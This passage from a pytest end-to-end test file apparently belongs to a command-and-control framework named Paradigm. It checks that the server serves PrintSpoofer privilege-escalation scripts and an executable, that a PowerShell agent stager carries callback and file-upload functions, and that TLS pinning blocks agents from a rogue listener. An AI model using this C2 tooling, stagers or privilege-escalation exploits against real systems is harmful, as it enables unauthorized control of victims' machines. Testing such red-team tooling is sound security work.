        f"{api.server_url}/privesc/printspoofer",
        headers=api._headers(),
        timeout=5,
    )
    assert r.status_code == 200, f"printspoofer returned {r.status_code}: {r.text}"
    data = r.json()

    # Both scripts must be present
    assert "Invoke-PrintSpooferLocal.ps1" in data, f"missing Invoke-PrintSpooferLocal.ps1, keys: {list(data.keys())}"
    assert "Invoke-SpoolSample.ps1" in data, f"missing Invoke-SpoolSample.ps1, keys: {list(data.keys())}"

    # Scripts should contain meaningful content (not empty)
    for name, content in data.items():
        assert len(content) > 100, f"{name} content too short ({len(content)} chars)"
        assert "function" in content.lower() or "param" in content.lower(), (
            f"{name} does not look like a PowerShell script"
        )


@pytest.mark.e2e
def test_privesc_printspoofer_exe_served(full_stack):
    """Verify GET /privesc/printspoofer/exe/PrintSpooferLocal.exe serves the EXE."""
    import requests as req

    api = full_stack.api
    r = req.get(
        f"{api.server_url}/privesc/printspoofer/exe/PrintSpooferLocal.exe",
        headers=api._headers(),
        timeout=5,
    )
    assert r.status_code == 200, f"printspoofer exe returned {r.status_code}: {r.text}"
    # EXE must start with MZ header
    assert r.content[:2] == b"MZ", f"expected MZ header, got {r.content[:4]!r}"
    assert len(r.content) > 1000, f"EXE too small ({len(r.content)} bytes)"


@pytest.mark.e2e
def test_privesc_printspoofer_exe_unknown_404(full_stack):
    """Verify GET /privesc/printspoofer/exe/unknown.exe returns 404."""
    import requests as req

    api = full_stack.api
    r = req.get(
        f"{api.server_url}/privesc/printspoofer/exe/unknown.exe",
        headers=api._headers(),
        timeout=5,
    )
    assert r.status_code == 404
    assert "unknown" in r.json()["error"].lower()


@pytest.mark.e2e
def test_stager_script_served(full_stack):
    """Download the stager script from the listener and verify its content."""
    import requests as req

    api, listener_info = full_stack
    port = listener_info["bind_port"]
    callback_host = listener_info["callback_host"]
    callback_port = listener_info["callback_port"]

    # Download agent.ps1 from the listener (use 127.0.0.1 since the listener
    # binds on 0.0.0.0 and the callback IP may not be a local interface)
    r = req.get(f"http://127.0.0.1:{callback_port}/agent.ps1", timeout=5)
    assert r.status_code == 200
    script = r.text

    # Verify it contains the right callback URL
    expected_server = f"http://{callback_host}:{callback_port}"
    assert expected_server in script
    assert "Register-Agent" in script
    assert "Check-In" in script
    assert "Invoke-UploadFile" in script
    assert "Post-Result" in script


@pytest.mark.e2e
@pytest.mark.winbox
@pytest.mark.skipif(not WINBOX_AVAILABLE, reason="winbox not found")
def test_tls_pinning_rejects_wrong_cert():
    """Agent pinned to listener 1's cert cannot connect to listener 2.

    Proves TLS pinning actually rejects MITM / different certs:
    1. Create TLS listener 1, spawn agent — agent registers (pin matches).
    2. Kill agent, delete listener 1.
    3. Create TLS listener 2 (different cert, different thumbprint).
    4. Re-run the SAME stager from step 1 — agent must NOT register
       because listener 2's cert has a different thumbprint.
    """
    import base64

    tmpdir = tempfile.mkdtemp(prefix="paradigm-e2e-pin-")
    storage_dir = os.path.join(tmpdir, "uploads")
    os.makedirs(storage_dir, exist_ok=True)

    server = ParadigmServer(
        bind_ip="127.0.0.1", bind_port=0, tls=False,
        storage_dir=storage_dir, dist_dir=_REPO_DIST,
    )
    http_server = werkzeug.serving.make_server("127.0.0.1", 0, server.app)
    srv_port = http_server.socket.getsockname()[1]
    Thread(target=http_server.serve_forever, daemon=True).start()

    api = ParadigmAPI.login(
        f"http://127.0.0.1:{srv_port}",
        "paradigm", server.auth.seeded_password,
    )

    try:
        # --- Step 1: Create TLS listener 1, verify agent connects ---
        listener1 = api.create_listener({
            "bind_port": 0, "bind_host": "0.0.0.0",
            "callback_host": CALLBACK_IP, "tls": True,
            "name": "pin-test-1",
        })
        tp1 = listener1["tls_thumbprint"]
        assert tp1 and len(tp1) == 64

        # Save the stager command — it has listener 1's thumbprint baked in
        stager_cmd_pinned_to_1 = api.get_stager_cmd(listener1["id"])
        assert "enc" in stager_cmd_pinned_to_1

        # Spawn agent with listener 1's stager
        _spawn_agent(api, listener1)
        agent = api.wait_for_agent(timeout=30)
        assert agent["hostname"]

        # Kill agent + delete listener 1
        api.exec(agent["id"], "__kill__", timeout=10)
        time.sleep(2)
        api.delete_agent(agent["id"])
        api.delete_listener(listener1["id"])
        time.sleep(1)

        # --- Step 2: Create TLS listener 2 (different cert) ---
        listener2 = api.create_listener({
            "bind_port": listener1["bind_port"],  # same port so the URL matches
            "bind_host": "0.0.0.0",
            "callback_host": CALLBACK_IP, "tls": True,
            "name": "pin-test-2",
        })
        tp2 = listener2["tls_thumbprint"]
        assert tp2 and len(tp2) == 64
        assert tp1 != tp2, "Two listeners must have different certs"

        # --- Step 3: Run the OLD stager (pinned to listener 1) against listener 2 ---
        # The encoded command has listener 1's thumbprint, but listener 2 is serving.
        # The agent should fail to connect because the cert doesn't match.
        subprocess.run(
            ["winbox", "exec", "--bg", stager_cmd_pinned_to_1],
            check=True,
        )

        # Wait a bit — agent should NOT register
        time.sleep(10)
        agents = api.get_agents()
        assert len(agents) == 0, (
            f"Agent connected despite wrong cert pin! "
            f"Expected 0 agents, got {len(agents)}. "
            f"Stager pinned to {tp1[:16]}... but listener has {tp2[:16]}..."
        )

    finally:
        api.stop_polling()
        http_server.shutdown()
        shutil.rmtree(tmpdir, ignore_errors=True)
